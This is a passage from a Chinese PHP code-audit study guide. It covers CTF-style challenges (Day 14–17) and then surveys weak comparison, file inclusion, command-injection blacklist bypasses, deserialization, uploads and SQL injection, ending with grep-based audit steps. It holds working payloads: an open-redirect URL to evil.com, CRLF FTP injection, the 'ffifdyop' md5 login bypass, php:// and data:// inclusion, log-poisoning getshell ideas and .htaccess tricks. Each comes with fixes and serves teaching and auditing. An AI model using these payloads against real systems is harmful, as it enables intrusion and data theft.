这时直接写 \<?php\ 会被包在字符串里，不会执行。用 \',)\ 先闭合字符串和数组，\%0a\ 换行，再写 \<?php ... ?>\，最后 \//\ 注释掉尾部残留。

**这就是"结构化上下文逃逸"** —— 和 Day4 的 XML、Day13 的 SQL 是同一个思路：先闭合、再注入、最后注释。

### 为什么这类洞在真实 CMS 里最多

因为它需要**两个条件同时成立**，而 CMS 里往往都成立：

1. 有全局变量注册（\extract\ / \parse_str\ / \$$\）
2. 有"用变量拼路径写文件"的地方（缓存、配置、日志、模板编译）

README 里的实例是 DuomiCMS 3.0：\common.php\ 全局注册 → \admin/admin_ping.php\ 里 \fwrite\ 写 PHP 文件 → 用变量覆盖伪造 admin 身份进入该文件 → getshell。

**三步全是变量覆盖串起来的，这就是"小洞串大洞"。**

### 修复

```php
// ① 永远不要 extract 请求数组
// ② 路径固定 + basename
$file = __DIR__ . '/cache/' . basename($this->id) . '.txt';
// ③ 内容不落 PHP 可执行目录；落盘目录禁止执行 PHP（Nginx location 禁止 .php）
```

**工程上最有效的一条**：上传/缓存目录用独立域名或 \location ~ \.php$ { deny all; }\ 禁掉 PHP 解析。这样即使写了马也跑不起来。

### 对应我的 lab

第 4 关（\?admin=1\）+ 第 3 关（路径穿越）的组合。

---

## Day 15 · Sleigh Ride —— $_SERVER['PHP_SELF'] 也是用户输入

### 代码

```php
class Redirect {
    public function startRedirect($params) {
        $parts = explode('/', $_SERVER['PHP_SELF']);   // 按斜杠切开
        $baseFile = end($parts);                       // 取最后一段
        $url = $baseFile . '?' . http_build_query($params);
        $this->setHeaders($url);
    }

    private function setHeaders($url) {
        $url = urldecode($url);                        // 解码一次
        header('Location: ' . $url);
        exit;
    }
}

if (isset($_GET['redirect'])) {
    (new Redirect())->startRedirect($_GET['params']);
}
```

### PHP_SELF 到底是什么

大多数人以为 \PHP_SELF\ 是"当前脚本的固定路径"。它确实是脚本路径，**但当 URL 用 PATH_INFO 形式时，PATH_INFO 部分会一起进 PHP_SELF**：

```
请求：  /redict/index.php/admin
PHP_SELF：/redict/index.php/admin
```

所以 \explode('/')\ 取最后一段 = \admin\ —— **这一段完全由用户控制**。

### 双编码怎么破防

程序做了 \urldecode\，看起来能"还原"URL。但这正好给了攻击者两次编码的机会：

| 层                      | 内容      | 谁解码        |
| ---------------------- | ------- | ---------- |
| 浏览器发出                  | \%252f\ | —          |
| 服务器（PHP 填充 PHP_SELF 前） | \%2f\   | Web 服务器解一次 |
| 程序 \urldecode\         | \/\     | PHP 再解一次   |

所以 \%252f%252fevil.com\ → 经过两次解码 → \//evil.com\。

### payload

```
http://target/index.php/http:%252f%252fevil.com?redirect=1
```

推演：

```
PHP_SELF   = /index.php/http:%252f%252fevil.com
explode    -> 最后一段 = http:%252f%252fevil.com
拼 params  -> http:%252f%252fevil.com?x=1
urldecode  -> http://evil.com?x=1
header(Location: http://evil.com?x=1)     -> 任意跳转
```

如果不用 \explode\ 截断（直接拿 PHP_SELF 拼），还能直接 XSS：在 URI 里塞 \"><script>\。

### 危害

- **开放重定向**：钓鱼链接看起来是你的域名
- **XSS**：\Location\ 里塞 \javascript:\ 或直接反射 HTML
- **配合 OAuth**：跳转参数被拿去带 token，可窃取授权码

### 修复

```php
// ① 用 SCRIPT_NAME 而不是 PHP_SELF（SCRIPT_NAME 不含 PATH_INFO）
$base = basename($_SERVER['SCRIPT_NAME']);

// ② 跳转地址白名单 / 只允许相对路径
if (!preg_match('#^/[a-z0-9/_-]*$#i', $target)) { die('bad'); }

// ③ 现代写法：不用 header 拼，前端用固定路由
```

### 这一关的通用规律

**\$_SERVER\ 里凡是带 \HTTP_\ 前缀的、以及 \PHP_SELF\ / \QUERY_STRING\ / \REQUEST_URI\，全是用户可控。** 只有 \REMOTE_ADDR\、\SCRIPT_FILENAME\、\DOCUMENT_ROOT\ 这类才是服务器给的（而且 \REMOTE_ADDR\ 在有反向代理时也可能被 \X-Forwarded-For\ 影响）。

---

## Day 16 · Poem —— $_REQUEST 是拷贝，不是引用

### 代码

```php
cleanInput($_GET);      // 全部强制转 int
cleanInput($_POST);
cleanInput($_COOKIE);

$mode = $_REQUEST['mode'];                       // 这里拿的是"没洗过"的
ftp_exec($ftp, 'SITE CHMOD 777 ' . $mode);
```

### 第一个漏洞：$_REQUEST 是拷贝

\$_REQUEST\ 里的数据是**从 \$_GET\ / \$_POST\ / \$_COOKIE\ 复制过来的**，不是引用。你改原数组，它不变。

```php
$_GET['a'] = '123abc';
cleanInput($_GET);                 // $_GET['a'] 变成 123
echo $_REQUEST['a'];               // 还是 '123abc'
```

所以"过滤了 \$_GET\ 却用 \$_REQUEST\ 取值" = **过滤了个寂寞**。

### 第二个漏洞：== 弱比较

代码里如果有：

```php
if ($_REQUEST['debug'] == 'admin') { ... }
```

传 \debug=0\，\0 == 'admin'\ 在 PHP 7 为真（PHP 8 已改）。这就是 Day1 的同款坑。

### payload

```
?mode=1%0a%0dDELETE%20test.file
```

\%0a%0d\ 是换行+回车，\%20\ 是空格。拼进 FTP 命令后变成：

```
SITE CHMOD 777 1
DELETE test.file
```

FTP 协议是**按行解析**的，于是"一条命令"变成了两条 —— **CRLF 注入**。

### 这个手法在哪些地方通用

凡是"用换行分隔命令"的协议都吃这一套：

| 场景               | 分隔符    | 后果            |
| ---------------- | ------ | ------------- |
| FTP 命令           | \\r\n\ | 执行任意 FTP 命令   |
| Redis（老版本）       | \\r\n\ | 写文件、写计划任务     |
| HTTP 头           | \\r\n\ | 响应拆分、XSS、缓存投毒 |
| 邮件头              | \\r\n\ | 邮件注入、发垃圾邮件    |
| LDAP / SMTP / 命令 | \\n\   | 注入额外指令        |

### 修复

```php
// ① 过滤完用过滤后的变量，不要再用 $_REQUEST
$mode = (int)$_REQUEST['mode'];
// ② 或干脆禁掉 $_REQUEST（php.ini: request_order = "GP"）
// ③ 拼外部命令/协议前，白名单校验
```

### 这一关是审计里最常见的"假防御"

看到过滤函数就以为安全，是新手最大的误区。**要追"最后那个变量是不是被过滤过的那一份"。** 常见的失配组合：

```
过滤 $_GET   -> 使用 $_REQUEST
过滤 $name   -> 使用 $this->name
过滤 $a       -> 使用 $a 的副本（赋值发生在过滤之前）
过滤 值       -> 使用 键
```

---

## Day 17 · Turkey Baster 2 —— md5 的 raw_output 把二进制塞进 SQL

### 代码

```php
$user = sanitizeInput($_POST['user']);        // addslashes
$pass = md5($this->password, true);           // 注意第二个参数是 true
$sql = "select count(p) from user where password = '$pass' and user = '$user'";
```

### \md5($s, true)\ 返回什么

| 第二个参数       | 返回             | 长度    |
| ----------- | -------------- | ----- |
| \false\（默认） | 32 位十六进制字符串    | 32 字节 |
| \true\      | **16 字节原始二进制** | 16 字节 |

二进制里可能出现**任意字节**，包括 \'\、\\\、\0x00\。

### 关键：找一个 md5 原始值里带单引号或反斜杠的输入

README 的做法是**直接 fuzz 1..1000**：

```php
for ($i = 1; $i <= 1000; $i++) {
    $h = md5($i, true);
    if (strpos($h, "'") !== false) { echo $i; }
}
```

找到了这样的值，就说明"用户完全可控的输入 → 经过 md5 → 产生了一个能闭合 SQL 字符串的字节"。

著名例子是 \ffifdyop\：\md5('ffifdyop', true)\ 开头是 \'or'6\ 这类字节序列（不同环境字节略差异），拼进 SQL 就是：

```sql
select count(p) from user where password = ''or'6...' and user = '...'
```

变成恒真条件 → 登录绕过。

### 为什么 addslashes 救不了

因为 \addslashes\ 作用在 \$user\ 上，而 \$pass\ 是 **md5 算出来的**，转义发生在 md5 之前（对原始密码转义），md5 之后产生的引号**没人管**。

**这就是"过滤的位置不对"**：过滤应该作用在"最终进入 SQL 的那个字符串"上。

### 修复

```php
$stmt = $pdo->prepare('select count(p) from user where password = ? and user = ?');
$stmt->execute([md5($password, true), $user]);
// 或者更好：password_hash / password_verify
```

### Day13 和 Day17 摆在一起看

|      | Day13                    | Day17             |
| ---- | ------------------------ | ----------------- |
| 过滤手段 | \addslashes\             | \addslashes\      |
| 怎么失效 | 被 \substr\ 截断，反斜杠留下、引号被砍 | md5 二进制产生新引号，绕过转义 |
| 本质   | 转义和截断的顺序问题               | 转义作用在了错误的阶段       |

**两关都在说同一句话：转义不是"调个函数"，而是"在正确的时机、对正确的那份数据做"。**

### 对应我的 lab

第 6 关（\a=QNKCDZO&b=240610708\ 的 0e 弱比较），同一类"哈希进了比较逻辑"的坑。

---

# 第 2 部分 · 横向专题（17 关背后必须补的底子）

17 关每关只讲一个点，但它们背后是 7 个大家族。这一部分把每个家族摊开，**以后审计按家族找，比按关卡背有用**。

## 2.1 类型转换与弱比较全家福

### 松散比较真值表（PHP 7 与 8 有差异）

| 表达式                  | PHP 7    | PHP 8    | 说明        |
| -------------------- | -------- | -------- | --------- |
| \0 == "a"\           | **true** | false    | 7 里字符串转 0 |
| \0 == ""\            | true     | false    |           |
| \null == false\      | true     | true     |           |
| \null == ""\         | true     | true     |           |
| \"0e123" == "0e456"\ | **true** | **true** | 都当 0      |
| \0e123 == "0"\       | true     | false    |           |
| \1e3 == "1000"\      | true     | true     | 都当数字      |
| \"abc" == 0\         | **true** | false    | 关键        |
| \[] == false\        | true     | true     | 空数组为假     |
| \"1" == "01"\        | true     | true     | 数字字符串按数字比 |

**记两条就够用**：

1. **字符串 vs 数字** → 字符串转数字
2. **两个数字字符串** → 都转数字（所以 0e 开头的哈希全是 0）

### 0e 哈希为什么能绕

```php
md5('QNKCDZO')   = 0e830400451993494058024219903391
md5('240610708') = 0e462097431906509019562988736854
```

两个都是 \0e...\ 形式，在 \==\ 比较时都被当成科学计数法的数字 → 都是 0 → 相等。

可绕的代码：

```php
if (md5($_GET['a']) == md5($_GET['b'])) { echo $flag; }
// 传 a=QNKCDZO&b=240610708
```

**修复**：\===\ 或 \hash_equals()\。

### 常用 0e 字符串（背下来）

```
QNKCDZO      md5: 0e830400451993494058024219903391
240610708    md5: 0e462097431906509019562988736854
aabg7XSs     md5: 0e087386482136013740957780965295
aabC9RqS     md5: 0e041022518165728065344349536299
```

### 还会在哪踩

| 场景                              | 坑                              |
| ------------------------------- | ------------------------------ |
| \in_array()\ / \array_search()\ | 默认松散（Day1）                     |
| \switch($x)\                    | 内部用 \==\，\"0e1"\ 能命中 \case 0\  |
| \strcmp()\ / \strcasecmp()\     | 传数组返回 null，\null == 0\ 为真 → 绕过 |
| \sort()\ / \max()\              | 混合类型排序结果意外                     |
| \in_array\ 数组里有 \0\             | 任何非数字字符串都"等于" 0（PHP 7）         |
| \json_decode\ 后比较               | 字符串数字仍是字符串，\=="admin"\ 可能被绕    |

PHP 8 大部分改了，但**生产环境大量还是 7.x**，这一节仍然必须会。

## 2.2 文件包含与路径穿越

### include 家族的区别

| 语句             | 文件不存在时      | 典型用途  |
| -------------- | ----------- | ----- |
| \include\      | 警告，继续       | 模板、片段 |
| \include_once\ | 警告，继续（只含一次） | 函数库   |
| \require\      | **致命错误，停止** | 核心配置  |
| \require_once\ | 致命错误，停止     | 类文件   |

**关键差别**：\include\ 是**执行** PHP 代码，\file_get_contents\ 是**读取**原文。同一个 payload，前者能 RCE，后者只能读源码。

### php:// 伪协议

| 协议             | 写法                                                      | 用途              | 条件                     |
| -------------- | ------------------------------------------------------- | --------------- | ---------------------- |
| \php://filter\ | \php://filter/convert.base64-encode/resource=index.php\ | 读源码（不被当 PHP 执行） | 任意                     |
| \php://input\  | \php://input\ + POST body                               | 执行 POST 内容当代码   | \allow_url_include=On\ |
| \data://\      | \data://text/plain,<?php phpinfo();?>\                  | 直接执行            | \allow_url_include=On\ |
| \phar://\      | \phar://upload/a.jpg/x.php\                             | 触发反序列化          | 已知 phar 文件             |
| \zip://\       | \zip://upload/a.zip%23shell.php\                        | 执行压缩包内文件        | 有上传点                   |

**审计口诀**：看到 \include\ + 变量 → 先想 \php://filter\；有上传点 → 想 \phar://\ 和 \zip://\。

### 路径穿越的 N 种写法

```
../              基本
....//           str_replace 只删一次（Day9）
..%2f            URL 编码
%2e%2e%2f        全编码
..%252f          双编码
..\/           Windows 混合
..%c0%af         超长 UTF-8（老版本）
....\/         反斜杠变体
```

### 无文件 getshell 的思路

没有上传点也能 RCE：

1. **包含 access.log**，把 \<?php ... ?>\ 写进 User-Agent
2. **包含 /proc/self/environ**，payload 塞 User-Agent
3. **包含 session 文件** \/tmp/sess_xxx\，payload 写进 session 值
4. **包含 /var/log/mail.log**，用 mail 发带 payload 的信
5. **包含上传临时文件** \/tmp/phpXXXXXX\

### 修复三层

```php
// ① 白名单（最好）
$allow = ['home', 'about', 'contact'];
if (!in_array($_GET['p'], $allow, true)) { die('bad'); }
include __DIR__ . '/pages/' . $_GET['p'] . '.php';
```

```php
// ② realpath + 前缀校验（次好）
$base = realpath(__DIR__ . '/pages');
$file = realpath($base . '/' . $_GET['p']);
if ($file === false || strpos($file, $base) !== 0) { die('bad'); }
include $file;
```

```ini
; ③ 关掉危险配置（兜底）
allow_url_include = Off
allow_url_fopen = Off
open_basedir = /var/www/html
```

## 2.3 命令执行与黑名单绕过

### 能执行命令的函数

```php
system($cmd);         // 输出并返回最后一行
exec($cmd, $out);     // 返回最后一行，全部输出进 $out
shell_exec($cmd);     // 返回全部输出
passthru($cmd);       // 直接输出二进制
popen($cmd, 'r');     // 管道
proc_open($cmd, ...); // 更底层
`$cmd`;               // 反引号 = shell_exec
```

### 命令连接符

| 符号    | 含义        |
| ----- | --------- |
| \;\   | 顺序执行      |
| \|\   | 管道        |
| \|    | \         |
| \&&\  | 前面成功才执行后面 |
| \&\   | 后台执行      |
| \$()\ | 命令替换      |
| 反引号   | 命令替换      |

### 黑名单绕过表（要背）

| 被拦     | 绕过                                                                                   |
| ------ | ------------------------------------------------------------------------------------ |
| \cat\  | \tac\ \more\ \less\ \head\ \tail\ \nl\ \sort\ \od\ \vi\ \rev\ \paste\ \dd\ \strings\ |
| \flag\ | \fla?\ \fla*\ \fl\+\ag\ \fla[a-z]\                                                   |
| 空格     | \$IFS$9\ \<\ \<>\ \%09\                                                              |
| \/\    | \${PATH:0:1}\ \$(printf \057)\                                                       |
| 引号     | 拼：\fl$a\                                                                             |
| 关键词    | 编码：\echo d2hvYW1p                                                                    |
| 换行     | \$'\n'\、\%0a\                                                                        |
| 管道被拦   | \$()\、反引号                                                                            |
| 长度限制   | 短命令：\ls\ \id\ \sh\                                                                   |

### 通配符最常用

```
cat fla?.txt        ? 匹配 1 个字符
cat fla*.txt        * 匹配任意
cat /???/????       /bin/cat 这种
```

### 修复

```php
// ① 别调 shell，用内置函数
unlink($file);                     // 而不是 system('rm '.$file)
// ② 必须调时用 escapeshellarg
system('ls ' . escapeshellarg($dir));
// ③ 白名单固定命令，参数用数组 + proc_open（不经过 shell）
```

## 2.4 反序列化最小必要

### 三个自动时机（背）

| 触发点                  | 调用的魔术方法                        |
| -------------------- | ------------------------------ |
| \new Foo()\          | \__construct\                  |
| \unserialize($s)\    | \__wakeup\（**不调 __construct**） |
| 对象销毁（脚本结束/引用清零）      | \__destruct\                   |
| \echo $obj\ / 字符串上下文 | \__toString\                   |
| \var_dump($obj)\     | \__debugInfo\（若有）              |
| \count($obj)\        | \Countable::count\             |
| \$obj[$k]\           | \ArrayAccess::offsetGet\       |
| \isset($obj->x)\     | \__isset\                      |
| \clone $obj\         | \__clone\                      |

**POP 链 = 从"入口魔术方法"走到"危险函数"的一条路径**，入口通常是 \__destruct\ / \__wakeup\。

### 序列化格式速记

```
O:4:"User":2:{s:4:"name";s:5:"admin";s:3:"age";i:18;}
|  |        |  |  |          |  |        |
|  |        |  |  |          |  |        值 18
|  |        |  |  |          |  类型 i=整数
|  |        |  |  |          属性名
|  |        |  |  属性个数
|  |        |  左括号
|  |        类名长度
|  类名

类型：O=对象 a=数组 s=字符串 i=整数 d=浮点 b=布尔 N=null
```

### 私有/保护属性的键名

```
private   $pwd -> 键名 = NUL + 类名 + NUL + pwd -> 长度 1+4+1+3 = 9
protected $pwd -> 键名 = NUL + *    + NUL + pwd -> 长度 1+1+1+3 = 6
```

长度必须精确，否则整个反序列化失败 —— **这是新手写 payload 最常见的失败原因**。

### 绕 __wakeup：CVE-2016-7124

属性个数写**大于真实个数**，PHP 会跳过 \__wakeup\（PHP < 5.6.25 / < 7.0.10）：

```
O:1:"A":2:{s:3:"cmd";s:2:"id";}      // 真实 1 个属性，写 2
```

### phar 反序列化

\phar://\ 在读文件时会**自动反序列化 meta-data**，不需要 \unserialize\：

```php
file_exists('phar://upload/a.phar/x.txt');   // 触发 meta-data 的 __wakeup
```

只要"能上传任意文件 + 有一处 \file_exists\/\filesize\/\getimagesize\ 且参数可控"，就可能 getshell。**PHP 8 只在生成 phar 时需要 \phar.readonly=0\，读取侧一直有效。**

### 修复

```php
unserialize($data, ['allowed_classes' => ['SafeClass']]);   // PHP 7+
// 或 json_decode
// 或签名校验（HMAC）后再反序列化
```

## 2.5 文件上传：判断写错才是主流

大多数人以为上传漏洞是"没检查后缀"。实际上**检查写错了**更常见。

### 六种错误写法

| 写法                                         | 为什么错                                                       |
| ------------------------------------------ | ---------------------------------------------------------- |
| \if ($_FILES['f']['type'] == 'image/png')\ | \type\ 来自**请求头**，Burp 一改就过                                 |
| \if (strpos($name, '.php') === false)\     | \a.php.jpg\ 含 php 但后缀是 jpg；反过来 \a.jpg.php\ 也过不了…**要看最终后缀** |
| \$ext = end(explode('.', $name))\          | \a.php.\ 结尾是空串；\a.php%00.jpg\ 老版本截断                        |
| \if (!preg_match('/php/i', $name))\        | \.phtml\ \.pht\ \.phar\ \.php5\ 照样执行                       |
| 先 \move_uploaded_file\ 再检查                 | 文件已经在磁盘上了，删掉也能用条件竞争抢执行                                     |
| 只改前端 \accept="image/*"\                    | 浏览器限制，Burp 直接绕                                             |

### 必须检查的四件事

```php
1. 真实类型（getimagesize / finfo），不是 $_FILES['type']
2. 最终后缀（pathinfo + 白名单，注意大小写）
3. 落地文件名由服务端生成（uuid），不用用户的名字
4. 落地目录禁止执行 PHP（Nginx/Apache 配置层面）
```

### 绕过 .htaccess / 配置文件

如果能上传 \.htaccess\ 且目录允许 \AllowOverride All\：

```apache
AddType application/x-httpd-php .jpg
```

之后传 \shell.jpg\ 就是 PHP。**这是最容易被忽略的一条**，所以"只允许图片后缀 + 目录可执行 + 允许 .htaccess"依然能被 getshell。

### 图片马的两种玩法

1. **图片头 + PHP 代码**，改后缀为 \.php\（绕过 \getimagesize\ 检查）
2. **纯图片 + 文件包含**：传 \a.jpg\，再找一处 \include\ 把 jpg 当 PHP 执行

## 2.6 SQL 注入：审计视角

### 只找一件事：字符串拼接

```php
// 危险形态（拼接）
$sql = "select * from t where id = $id";
$sql = "select * from t where name = '" . $name . "'";
$sql = "select * from t where id = {$_GET['id']}";
$sql = sprintf("select * from t where id = %s", $_GET['id']);
$sql = "select * from t order by $col";          // 列名也拼
$sql = "select * from t limit $start, $num";     // limit 也拼
```

```php
// 安全形态（预处理）
$stmt = $pdo->prepare('select * from t where id = ?');
$stmt->execute([$id]);
```

### 预处理也会失效的四种情况

| 情况                 | 说明                       |
| ------------------ | ------------------------ |
| 拼接**表名/列名/排序方向**   | 预处理只能绑"值"，绑不了标识符 → 必须白名单 |
| \ORDER BY ?\       | 语法错误，有人改成拼接 → 又注入        |
| \LIMIT ?, ?\ 用字符串绑 | 老 PDO 会加引号导致语法错，开发者改成拼接  |
| 二次注入               | 入库时转义了，取出来拼进新 SQL 时没转义   |

### 盲注最小工具集

```sql
and 1=1               正常
and 1=2               异常    -> 存在布尔盲注
and sleep(3)          延迟    -> 存在时间盲注
and extractvalue(1,concat(0x7e,database()))    -> 报错注入
union select 1,2,3                             -> 联合注入，先看回显位
```

### 防御

```php
// ① 预处理（值）
// ② 白名单（标识符）
$cols = ['id', 'name', 'age'];
$col = in_array($_GET['col'], $cols, true) ? $_GET['col'] : 'id';
// ③ 最小权限数据库账号（不要 root）
// ④ 关掉详细报错（display_errors = Off）
```

## 2.7 字符串/正则函数陷阱表

这一张表是审计时的"高危函数速查"，每个都对应过真实 CVE。

| 函数                          | 陷阱                                          | 后果         |
| --------------------------- | ------------------------------------------- | ---------- |
| \str_replace\               | 单次扫描，可嵌套构造（Day9）                            | 过滤绕过       |
| \preg_replace\              | 字符类范围写错（Day6）、\/e\（Day8）                    | 删除任意文件、RCE |
| \preg_match\                | 未加 \^$\ 锚点 → 只匹配子串；\/m\ 多行                  | 校验绕过       |
| \substr\                    | 截断破坏转义（Day13）                               | SQL 注入     |
| \addslashes\                | 只处理 4 个字符；宽字节 \%df%27\ 可绕（GBK）              | SQL 注入     |
| \htmlspecialchars\          | 默认不转单引号（Day2、Day12）                         | XSS        |
| \htmlentities\              | 同上，且对多字节有编码问题                               | XSS        |
| \strip_tags\                | 不防属性里的 \onerror\                            | XSS        |
| \strpos\ / \stripos\        | 返回 0 时被当 false（我的 lab L2）                   | 逻辑绕过       |
| \in_array\ / \array_search\ | 默认松散（Day1）                                  | 白名单绕过      |
| \parse_str\                 | 无第二参污染作用域（Day7）                             | 变量覆盖       |
| \extract\                   | 默认覆盖（Day10、Day14）                           | 变量覆盖       |
| \intval\ / \(int)\          | 只取前缀数字，\1 or 1=1\ → 1（安全）；但 \0x1A\ → 0      | 视上下文       |
| \json_decode\               | 第二个参数 \true\ 才返回数组；否则返回对象，属性可控              | 属性注入       |
| \unserialize\               | 类可控、魔术方法自动触发                                | RCE        |
| \file_get_contents\         | 支持 \http://\ \php://\ \file://\             | SSRF / 任意读 |
| \curl_exec\                 | URL 可控 → SSRF；\CURLOPT_FOLLOWLOCATION\ 可跳内网 | SSRF       |
| \simplexml_load_string\     | 老版本加载外部实体                                   | XXE        |

### 一个判断"过滤够不够"的笨办法

对每一处过滤，问三个问题：

1. **作用对象**：过滤的是不是最后用的那个变量？（Day16）
2. **覆盖字符**：我要防的字符，它真的防住了吗？在 3v4l 跑一遍看输出（Day6）
3. **顺序时机**：过滤在拼接前还是后？转义在截断前还是后？（Day13、Day17）

三个问题任何一个答不上来，就当没过滤。

# 第 3 部分 · 一套能照着做的审计流程

## 3.1 开局：先摸清"这是什么东西"

```
1. 看入口文件（index.php / admin.php / api.php）
2. 看目录结构（upload/ cache/ install/ 有没有）
3. 看框架（ThinkPHP / Laravel / CI / 原生）—— 框架有已知 CVE，先搜版本
4. 看 php.ini（display_errors / allow_url_include / open_basedir）
```

**框架没认出来就去打业务漏洞，等于白费一半时间。**

## 3.2 用 grep 把危险点捞出来

在源码根目录依次跑（Windows 用 Git Bash 或把 grep 换成搜索工具）：

```bash
# 1. 代码执行
grep -rn --include=*.php -E "eval\(|assert\(|create_function\(|preg_replace\(|call_user_func" .

# 2. 命令执行
grep -rn --include=*.php -E "system\(|exec\(|shell_exec\(|passthru\(|popen\(|proc_open\(|pcntl_exec" .

# 3. 文件包含
grep -rn --include=*.php -E "(include|require)(_once)?\(\s*\$" .

# 4. 文件写/删
grep -rn --include=*.php -E "file_put_contents\(|fwrite\(|unlink\(|rename\(|move_uploaded_file" .

# 5. 变量覆盖
grep -rn --include=*.php -E "extract\(|parse_str\(" .

# 6. 反序列化
grep -rn --include=*.php -E "unserialize\(" .

# 7. SQL 拼接（含变量又在引号里的）
grep -rn --include=*.php -E "(select|insert|update|delete).*\$(_GET|_POST|_REQUEST|_COOKIE)" -i .

# 8. 用户输入直接进输出
grep -rn --include=*.php -E "echo.*\$_(GET|POST|REQUEST|COOKIE)" .
```

（块里的 \( 是转义括号、\$ 是转义美元符，grep -E 里必须这么写；Windows 没有 grep 就用 VS Code 全局搜索，把括号去掉再搜。）

## 3.3 找到点之后：三格法

对每个可疑点，填这三格，填不完就是没看懂：

| 格   | 内容                     |
| --- | ---------------------- |
| 输入  | 哪个 \$_\ 变量？经过哪些处理？     |
| 去向  | 进了哪个危险函数？在什么位置（第几个参数）？ |
| 过滤  | 有没有？在拼接前还是后？作用于哪一份数据？  |

## 3.4 判断能不能真的打：四个"卡点"

```
① 变量真的可控吗（有没有被覆盖/默认值挡掉）
② 过滤真的绕不过吗（用 3v4l 实测，别猜）
③ 环境真的支持吗（版本、扩展、配置）
④ 危害链真的通吗（有写权限？能访问？能执行？）
```

**四个都过才叫"可利用"。少一个就是"疑似"。**

## 3.5 报告怎么写（企业里这才是交付物）

```
标题：XXXX 系统 XXX 功能 任意文件删除漏洞
1. 漏洞位置   文件:行号
2. 漏洞等级   严重/高/中/低 + 理由
3. 复现步骤   1. 访问 ... 2. 抓包改 ... 3. 观察 ...
4. 请求/响应  原始 HTTP
5. 成因分析   哪一行、为什么、属于哪类
6. 影响范围   能删什么、需不需要登录
7. 修复建议   代码级 + 配置级
8. 参考       同类 CVE / OWASP
```

---

# 第 4 部分 · 回头再看这 17 关

## 4.1 17 关只有 6 类根因

| 根因                                   | 涉及 Day       |
| ------------------------------------ | ------------ |
| ① 类型转换 / 弱比较                         | 1、16、17      |
| ② 过滤函数用错或参数没给全                       | 2、6、9、12     |
| ③ 用户能决定"名字"（类名、变量名、路径、文件名）           | 3、7、10、14、15 |
| ④ 结构化语言拼接（SQL / XML / FTP 命令 / 文件内容） | 4、5、13、16、17 |
| ⑤ 拦住了但没停下                            | 10           |
| ⑥ 过滤的和用的不是同一个东西                      | 16、11        |

**审计时按这 6 条去套，比背 17 个 payload 有用得多。**

## 4.2 17 关总表（含"现在该不该看"）

| Day | 代号              | 考点                            | 难度   | 建议           |
| --- | --------------- | ----------------------------- | ---- | ------------ |
| 1   | Wish List       | \in_array\ 弱比较                | ★    | **必看**       |
| 2   | Twig            | \htmlspecialchars\ 默认参数       | ★★   | 可看（你会 XSS）   |
| 3   | Snow Flake      | \class_exists\ + \__autoload\ | ★★★  | **必看**       |
| 4   | False Beard     | XML 结构注入                      | ★★★  | 以后再看         |
| 5   | postcard        | \mail\ 第 5 参                  | ★★★  | 以后看（要 Linux） |
| 6   | Forst Pattern   | 正则字符类范围                       | ★★   | **必看**       |
| 7   | Bell            | \parse_str\ 变量覆盖              | ★★   | **必看**       |
| 8   | Candle          | \preg_replace\ /e             | ★★   | 只看原理         |
| 9   | Rabbit          | \str_replace\ 单次              | ★    | **必看**       |
| 10  | Anticipation    | 拦了没 exit                      | ★★★  | **必看**       |
| 11  | Pumpkin Pie     | 反序列化正则绕过                      | ★★★★ | 学完反序列化再看     |
| 12  | String Lights   | 只转 value 没转 key               | ★★   | 可看           |
| 13  | Turkey Baster   | \addslashes\ 被截断              | ★★★  | 学完 SQL 再看    |
| 14  | Snowman         | \extract\ + 写文件               | ★★★★ | **必看**       |
| 15  | Sleigh Ride     | \PHP_SELF\ 可控                 | ★★   | **必看**       |
| 16  | Poem            | \$_REQUEST\ 是拷贝               | ★★★★ | 以后再看         |
| 17  | Turkey Baster 2 | \md5\ raw + SQL               | ★★★  | 学完 SQL 再看    |

**推荐顺序（现在就能懂的 8 关）**：Day1 → 9 → 6 → 7 → 10 → 15 → 14 → 3
**先跳过**：4、5、11、16（偏门或要前置）、8（已过时）、13、17（等 SQL）、2、12（XSS 你会了）

## 4.3 一页速查：看到这个 → 想到这个

| 看到                                      | 想到                          |
| --------------------------------------- | --------------------------- |
| \$name = $_FILES[...]['name']\          | 文件名可控 → 后缀判断怎么做的            |
| \in_array(\ 没有第三个参数                     | 弱比较绕过（Day1）                 |
| \extract($_GET)\ / \parse_str($s)\      | 变量覆盖（Day7/10/14）            |
| \include $file\                         | \php://filter\ / 路径穿越（Day9） |
| \str_replace('../','',...)\             | \....//\（Day9）              |
| \preg_replace('/[...]/')\               | 字符类范围看错（Day6）               |
| \header('Location: ...')\ 后面没 exit      | 拦了没停（Day10）                 |
| \assert('$x ...')\                      | 代码执行（Day10，老版本）             |
| \unserialize($_COOKIE[...])\            | 反序列化 + POP 链（Day11）         |
| \foreach($_GET as $k=>$v)\ 只处理 \$v\     | 键没过滤（Day12）                 |
| \addslashes\ 之后还有 \substr\              | 转义被截断（Day13）                |
| \file_put_contents($this->x, $this->y)\ | 任意写（Day14）                  |
| \$_SERVER['PHP_SELF']\                  | 可控 → 跳转/XSS（Day15）          |
| 过滤 \$_GET\ 却用 \$_REQUEST\               | 过滤无效（Day16）                 |
| \md5($s, true)\ 拼进 SQL                  | 二进制逃逸（Day17）                |
| \$_SERVER['HTTP_X_FORWARDED_FOR']\      | 可伪造 IP                      |
| \unserialize\ 之前用正则过滤                   | 必被绕（Day11）                  |

## 4.4 你现在该怎么用这套东西

1. **先打我的 10 关**（http://127.0.0.1/php2/Part1/lab/），能真跑、真出 flag
2. **按推荐顺序读 README**：Day1 → 9 → 6 → 7 → 10 → 15 → 14 → 3
3. **每读完一天，回我的 lab 找对应关**（上面每关末尾都写了对应关系）
4. **README 里的"实例分析"只看结论**（piwigo、WeEngine、DuomiCMS 那些），别跟着复现，环境不对
5. **学完 Day1–10 之后**，再回来看第 2 部分的七个专题，会有"原来如此"的感觉

\PHP-CTF-Docker\ 那 17 个目录是每关的 CTF 挑战源码。等你过完基础，我可以把**不需要 MySQL 的那几关**（day2/3/5/6/7/16）直接丢进你的 phpstudy，变成能真打的关卡。

---

> 一句话总结：
> **漏洞不是"某个函数有 bug"，而是"数据从可控的地方走到了危险的地方，中间的保护没生效"。**
> 17 关把"保护没生效"的 6 种方式各演示了一遍 —— 这就是它们的全部价值。
